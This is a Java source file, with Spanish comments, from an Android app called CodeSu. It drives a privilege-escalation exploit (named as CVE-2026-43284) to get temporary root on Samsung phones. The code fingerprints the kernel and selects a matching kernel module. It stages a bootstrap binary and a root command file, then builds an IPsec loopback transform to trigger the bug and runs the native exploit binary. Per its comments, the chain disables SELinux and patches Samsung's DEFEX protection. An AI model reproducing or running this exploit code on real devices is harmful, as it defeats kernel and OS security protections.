package com.codehub.app.codesu.util;

import android.content.Context;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.os.Build;
import android.util.Log;

import java.io.BufferedReader;
import java.io.File;
import java.io.IOException;
import java.io.InputStreamReader;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.nio.file.Files;
import java.nio.file.StandardCopyOption;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * Motor de root temporal para Samsung (exploit CVE-2026-43284).
 *
 * <p>Cadena: el exploit nativo carga un modulo de kernel especifico del KMI del
 * dispositivo; ese modulo desactiva SELinux, parchea las comprobaciones de
 * Samsung (DEFEX) y lanza el bootstrap de CodeSu con el contexto de init y
 * uid 0. El bootstrap ejecuta el comando de arranque que CodeSu escribio antes
 * del exploit, de modo que el servidor Binder de CodeSu arranca directamente
 * como root, sin gestor externo y sin depender de ADB.
 *
 * <p>El root es efimero: desaparece al reiniciar. El exploit solo puede
 * ejecutarse una vez por arranque, asi que un segundo intento exige reiniciar.
 *
 * <p>El componente nativo (exploit y modulos de kernel) es GPL-2.0-only.
 */
public final class CodeSuSamsungRoot {

    private static final String TAG = "CodeSuSamsungRoot";
    private static final String PREFS = "codesu_samsung_root";
    private static final String PREF_LAST_RESULT = "last_result";
    private static final String PREF_LAST_RUN = "last_run";

    /** Marcador del exploit: nodo del kernel que actsua como mutex del arranque. */
    private static final String HOOK_NODE = "/dev/df";
    private static final String NATIVE_EXPLOIT = "libcodesu_samsung.so";
    private static final String NATIVE_BOOTSTRAP = "libcodesu_bootstrap.so";
    /** Carpeta de almacenamiento protegido por dispositivo (mismo prefijo que usa el modulo). */
    private static final String DEVICE_DIR = "/data/user_de/0/com.codehub.app";
    private static final String BOOTSTRAP_PATH = DEVICE_DIR + "/b";
    private static final String COMMAND_PATH = DEVICE_DIR + "/srvcmd";
    private static final String ACTIVE_MARKER = "samsung-root-active";

    private static final long RUN_TIMEOUT_SECONDS = 120L;
    private static final int MIN_API = Build.VERSION_CODES.S;

    /** Modulos de kernel disponibles: { KMI androidNN, version mayor, version menor }. */
    private static final String[][] MODULES = {
            {"12", "5", "10"},
            {"13", "5", "10"},
            {"13", "5", "15"},
            {"14", "5", "15"},
            {"14", "6", "1"},
            {"15", "6", "6"},
            {"16", "6", "12"},
            {"17", "6", "18"},
    };

    private CodeSuSamsungRoot() {
    }

    /** Linea de log del motor de inyeccion. */
    public interface Log {
        void log(String line);
    }

    /** Estado del motor en el dispositivo actual. */
    public static final class Status {
        public final boolean supported;
        public final boolean eligible;
        public final boolean injectedActive;
        public final boolean suAvailable;
        public final String manufacturer;
        public final String model;
        public final String androidVersion;
        public final String kernel;
        public final int kmi;
        public final String moduleId;
        public final boolean exactMatch;
        public final String notes;

        Status(boolean supported, boolean eligible, boolean injectedActive, boolean suAvailable,
               String manufacturer, String model, String androidVersion, String kernel,
               int kmi, String moduleId, boolean exactMatch, String notes) {
            this.supported = supported;
            this.eligible = eligible;
            this.injectedActive = injectedActive;
            this.suAvailable = suAvailable;
            this.manufacturer = manufacturer;
            this.model = model;
            this.androidVersion = androidVersion;
            this.kernel = kernel;
            this.kmi = kmi;
            this.moduleId = moduleId;
            this.exactMatch = exactMatch;
            this.notes = notes;
        }

        /** Resumen de una linea para la interfaz. */
        public String summary() {
            if (!supported) return "No compatible con este dispositivo";
            if (injectedActive) return "Root temporal activo en este arranque";
            if (suAvailable) return "Hay un gestor root con su disponible";
            if (!eligible) return "Sin modulo compatible con este kernel";
            return "Disponible (" + moduleId + ")";
        }
    }

    /** Comprueba dispositivo, kernel y disponibilidad del modulo. */
    public static Status inspect(Context context) {
        Context app = context.getApplicationContext();
        String manufacturer = Build.MANUFACTURER == null ? "" : Build.MANUFACTURER;
        String model = Build.MODEL == null ? "" : Build.MODEL;
        String androidVersion = Build.VERSION.RELEASE == null ? "" : Build.VERSION.RELEASE;
        String kernel = kernelRelease();

        boolean arm64 = Build.SUPPORTED_ABIS != null && Build.SUPPORTED_ABIS.length > 0
                && "arm64-v8a".equals(Build.SUPPORTED_ABIS[0]);
        boolean supported = Build.VERSION.SDK_INT >= MIN_API && arm64;

        int[] parsed = parseKernel(kernel);
        int kmi = parsed[2];
        String moduleId = "";
        boolean exact = false;
        if (parsed[0] > 0) {
            String[] selected = selectModule(kmi, parsed[0], parsed[1]);
            if (selected != null) {
                moduleId = "android" + selected[0] + "-" + selected[1] + "." + selected[2];
                exact = selected[0].equals(String.valueOf(kmi));
            }
        }

        boolean isSamsung = manufacturer.toLowerCase(java.util.Locale.ROOT).contains("samsung");
        StringBuilder notes = new StringBuilder();
        if (!supported) {
            notes.append(Build.VERSION.SDK_INT < MIN_API
                    ? "Requiere Android 12 o posterior. "
                    : "Requiere arm64. ");
        } else if (!isSamsung) {
            notes.append("Dispositivo no Samsung: el modulo parchea DEFEX de Samsung y puede fallar. ");
        }
        if (parsed[0] > 0 && moduleId.isEmpty()) {
            notes.append("El kernel " + parsed[0] + "." + parsed[1]
                    + " no tiene modulo de kernel compilado. ");
        } else if (!exact && !moduleId.isEmpty()) {
            notes.append("Modulo mas cercano al KMI detectado: comprueba el log. ");
        }
        if (logBufferDisabled()) {
            notes.append("Ajustes de desarrollador: buffer de registro en Off puede impedir el exploit. ");
        }

        boolean eligible = supported && !moduleId.isEmpty();
        boolean injected = isInjectedRootActive(app);
        boolean su = hasSuBinary();

        return new Status(supported, eligible, injected, su, manufacturer, model, androidVersion,
                kernel, kmi, moduleId, exact, notes.toString().trim());
    }

    /** True cuando el exploit de este arranque ya se disparo. */
    public static boolean isInjectedRootActive(Context context) {
        try {
            if (new File(HOOK_NODE).exists()) return true;
        } catch (SecurityException ignored) {
        }
        try {
            File marker = new File(context.getApplicationContext().getFilesDir(), ACTIVE_MARKER);
            return marker.exists();
        } catch (Exception ignored) {
            return false;
        }
    }

    /** True cuando el sistema tiene un binario su de un gestor root. */
    public static boolean hasSuBinary() {
        String[] paths = {"/system/bin/su", "/system/xbin/su", "/sbin/su", "/debug_ramdisk/su"};
        for (String path : paths) {
            try {
                if (new File(path).exists()) return true;
            } catch (SecurityException ignored) {
            }
        }
        return false;
    }

    /**
     * Ejecuta el exploit y arranca el servidor de CodeSu como root.
     * Bloqueante: llamar desde un hilo de trabajo.
     *
     * @return mensaje final para la interfaz.
     */
    public static String activate(Context context, Log logger) {
        Context app = context.getApplicationContext();
        Status status = inspect(app);
        if (!status.supported) {
            return "El motor de root temporal no es compatible con este dispositivo. "
                    + (status.notes.isEmpty() ? "" : status.notes);
        }
        if (!status.eligible) {
            return "Este kernel no tiene modulo compatible: " + status.kernel + ". "
                    + (status.notes.isEmpty() ? "" : status.notes);
        }
        if (isInjectedRootActive(app)) {
            return "La inyeccion ya se ejecuto en este arranque. Reinicia el telefono para repetirla.";
        }

        File nativeDir = app.getApplicationInfo().nativeLibraryDir == null
                ? null : new File(app.getApplicationInfo().nativeLibraryDir);
        if (nativeDir == null) return "No se encontro la carpeta nativa de la app.";

        File exploit = new File(nativeDir, NATIVE_EXPLOIT);
        File bootstrap = new File(nativeDir, NATIVE_BOOTSTRAP);
        if (!exploit.exists() || !bootstrap.exists()) {
            return "El componente nativo de inyeccion no esta en esta build (solo arm64).";
        }

        try {
            stageBootstrap(app, bootstrap);
            writeServerCommand(app);
        } catch (Exception error) {
            Log.e(TAG, "Could not stage the injection", error);
            return "No se pudo preparar la inyeccion: " + message(error);
        }

        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.P) {
            return "La inyeccion necesita Android 9 o posterior para el socket IPsec.";
        }

        int exitCode;
        try {
            exitCode = runExploit(app, exploit, logger);
        } catch (Exception error) {
            Log.e(TAG, "Injection failed", error);
            return "La inyeccion fallo: " + message(error);
        }

        if (exitCode != 0) {
            saveResult(app, "La inyeccion termino con codigo " + exitCode + ".");
            return "La inyeccion fallo (codigo " + exitCode + "). Revisa el log: si el kernel esta "
                    + "parcheado contra CVE-2026-43284 no hay metodo disponible.";
        }

        boolean binder = waitForServer();
        if (!binder) {
            saveResult(app, "El exploit termino, pero el servidor no respondio.");
            return "El exploit termino, pero el servidor CodeSu no arranco como root. Revisa el log.";
        }

        touchMarker(app);
        saveResult(app, "Root temporal activo.");
        return "Root temporal activo. El servidor CodeSu arranco como root (uid 0).";
    }

    /** Ultimo resultado guardado del motor. */
    public static String lastResult(Context context) {
        try {
            return context.getApplicationContext().getSharedPreferences(PREFS, Context.MODE_PRIVATE)
                    .getString(PREF_LAST_RESULT, "");
        } catch (Exception ignored) {
            return "";
        }
    }

    private static int runExploit(Context app, File exploit, Log logger) throws Exception {
        IpSecManager ipsec = (IpSecManager) app.getSystemService(Context.IPSEC_SERVICE);
        if (ipsec == null) throw new IllegalStateException("IpSecManager no disponible");

        IpSecManager.UdpEncapsulationSocket encapSock = ipsec.openUdpEncapsulationSocket();
        try {
            InetAddress loopback = InetAddress.getByName("127.0.0.1");
            IpSecManager.SecurityParameterIndex spiObj = ipsec.allocateSecurityParameterIndex(loopback);
            try {
                byte[] aesKey = new byte[32];
                new SecureRandom().nextBytes(aesKey);

                DatagramSocket senderSock = new DatagramSocket();
                int senderPort = senderSock.getLocalPort();
                senderSock.close();

                IpSecTransform transform = new IpSecTransform.Builder(app)
                        .setEncryption(new IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, aesKey))
                        .setIpv4Encapsulation(encapSock, senderPort)
                        .buildTransportModeTransform(loopback, spiObj);
                try {
                    return runBinary(exploit, logger, encapSock.getPort(), spiObj.getSpi(),
                            aesKey, senderPort);
                } finally {
                    transform.close();
                }
            } finally {
                spiObj.close();
            }
        } finally {
            encapSock.close();
        }
    }

    private static int runBinary(File bin, Log logger, int encapPort, int spi, byte[] aesKey,
                                 int senderPort) throws Exception {
        List<String> cmd = new ArrayList<>();
        cmd.add(bin.getAbsolutePath());
        cmd.add("--encap-port");
        cmd.add(String.valueOf(encapPort));
        cmd.add("--sender-port");
        cmd.add(String.valueOf(senderPort));
        cmd.add("--spi");
        cmd.add(Integer.toUnsignedString(spi));
        cmd.add("--aes-key");
        cmd.add(hex(aesKey));

        ProcessBuilder pb = new ProcessBuilder(cmd);
        pb.redirectErrorStream(true);
        Process process = pb.start();
        try (BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream()))) {
            String line;
            while ((line = reader.readLine()) != null) {
                if (logger != null) logger.log(line);
            }
        }
        if (!process.waitFor(RUN_TIMEOUT_SECONDS, TimeUnit.SECONDS)) {
            process.destroyForcibly();
            throw new IOException("El exploit no termino en " + RUN_TIMEOUT_SECONDS + " segundos");
        }
        return process.exitValue();
    }

    /** Copia el bootstrap al directorio protegido por dispositivo y lo marca ejecutable. */
    private static void stageBootstrap(Context app, File bootstrap) throws IOException {
        File dir = deviceDir(app);
        File target = new File(dir, "b");
        Files.copy(bootstrap.toPath(), target.toPath(), StandardCopyOption.REPLACE_EXISTING);
        if (!target.setExecutable(true, false)) {
            throw new IOException("No se pudo marcar el bootstrap como ejecutable");
        }
    }

    /** Escribe el comando que el bootstrap ejecutara como root. */
    private static void writeServerCommand(Context app) throws IOException {
        File dir = deviceDir(app);
        String command = CodeSuEmbeddedServer.serverLaunchCommand(app);
        Files.write(new File(dir, "srvcmd").toPath(), command.getBytes("UTF-8"));
    }

    private static File deviceDir(Context app) throws IOException {
        Context protectedContext = app.createDeviceProtectedStorageContext();
        File files = protectedContext.getFilesDir();
        if (files == null) throw new IOException("Sin almacenamiento protegido por dispositivo");
        File parent = files.getParentFile();
        if (parent == null) throw new IOException("Sin carpeta de paquete");
        if (!parent.exists() && !parent.mkdirs()) {
            throw new IOException("No se pudo crear " + parent.getAbsolutePath());
        }
        return parent;
    }

    private static boolean waitForServer() {
        long deadline = System.currentTimeMillis() + 30_000L;
        while (System.currentTimeMillis() < deadline) {
            if (CodeSuEmbeddedServer.isConnected()) return true;
            try {
                Thread.sleep(250L);
            } catch (InterruptedException interrupted) {
                Thread.currentThread().interrupt();
                return false;
            }
        }
        return CodeSuEmbeddedServer.isConnected();
    }

    private static void touchMarker(Context app) {
        try {
            File marker = new File(app.getFilesDir(), ACTIVE_MARKER);
            //noinspection ResultOfMethodCallIgnored
            marker.createNewFile();
        } catch (Exception ignored) {
        }
    }

    private static void saveResult(Context app, String result) {
        try {
            app.getSharedPreferences(PREFS, Context.MODE_PRIVATE).edit()
                    .putString(PREF_LAST_RESULT, result)
                    .putLong(PREF_LAST_RUN, System.currentTimeMillis())
                    .apply();
        } catch (Exception ignored) {
        }
    }

    /** Version del kernel tal y como la ve uname. */
    private static String kernelRelease() {
        try {
            String release = System.getProperty("os.version");
            if (release != null && !release.isEmpty()) return release;
        } catch (Exception ignored) {
        }
        return "";
    }

    /** Extrae version mayor, menor y KMI (androidNN) del release del kernel. */
    static int[] parseKernel(String release) {
        int major = -1;
        int minor = -1;
        int kmi = -1;
        if (release == null) return new int[]{major, minor, kmi};
        Matcher matcher = Pattern.compile("^(\\d+)\\.(\\d+)").matcher(release);
        if (matcher.find()) {
            try {
                major = Integer.parseInt(matcher.group(1));
                minor = Integer.parseInt(matcher.group(2));
            } catch (NumberFormatException ignored) {
            }
        }
        int index = release.indexOf("android");
        if (index >= 0) {
            String tail = release.substring(index + "android".length());
            Matcher digits = Pattern.compile("^\\d+").matcher(tail);
            if (digits.find()) {
                try {
                    kmi = Integer.parseInt(digits.group());
                } catch (NumberFormatException ignored) {
                }
            }
        }
        return new int[]{major, minor, kmi};
    }

    /**
     * Elige el modulo: coincide la version exacta del kernel y, entre los
     * candidatos de esa version, el KMI mas cercano al detectado.
     */
    static String[] selectModule(int kmi, int major, int minor) {
        String[] best = null;
        int bestDistance = Integer.MAX_VALUE;
        for (String[] row : MODULES) {
            int rowMajor = Integer.parseInt(row[1]);
            int rowMinor = Integer.parseInt(row[2]);
            if (rowMajor != major || rowMinor != minor) continue;
            if (row[0].equals(String.valueOf(kmi))) return row;
            int rowKmi = Integer.parseInt(row[0]);
            int distance = Math.abs(rowKmi - kmi);
            if (distance < bestDistance
                    || (distance == bestDistance && best != null
                    && rowKmi < Integer.parseInt(best[0]))) {
                best = row;
                bestDistance = distance;
            }
        }
        return best;
    }

    /** Ajustes de desarrollador con el buffer de registro desactivado. */
    private static boolean logBufferDisabled() {
        String tag = systemProperty("persist.log.tag", "");
        if (tag == null || tag.isEmpty()) return false;
        return Character.toUpperCase(tag.charAt(0)) == 'S';
    }

    private static String systemProperty(String key, String fallback) {
        try {
            Class<?> cls = Class.forName("android.os.SystemProperties");
            return String.valueOf(cls.getMethod("get", String.class, String.class)
                    .invoke(null, key, fallback));
        } catch (Exception error) {
            return fallback;
        }
    }

    private static String hex(byte[] bytes) {
        StringBuilder builder = new StringBuilder(bytes.length * 2);
        for (byte value : bytes) {
            builder.append(String.format("%02x", value));
        }
        return builder.toString();
    }

    private static String message(Exception error) {
        return error.getMessage() == null ? error.getClass().getSimpleName() : error.getMessage();
    }
}
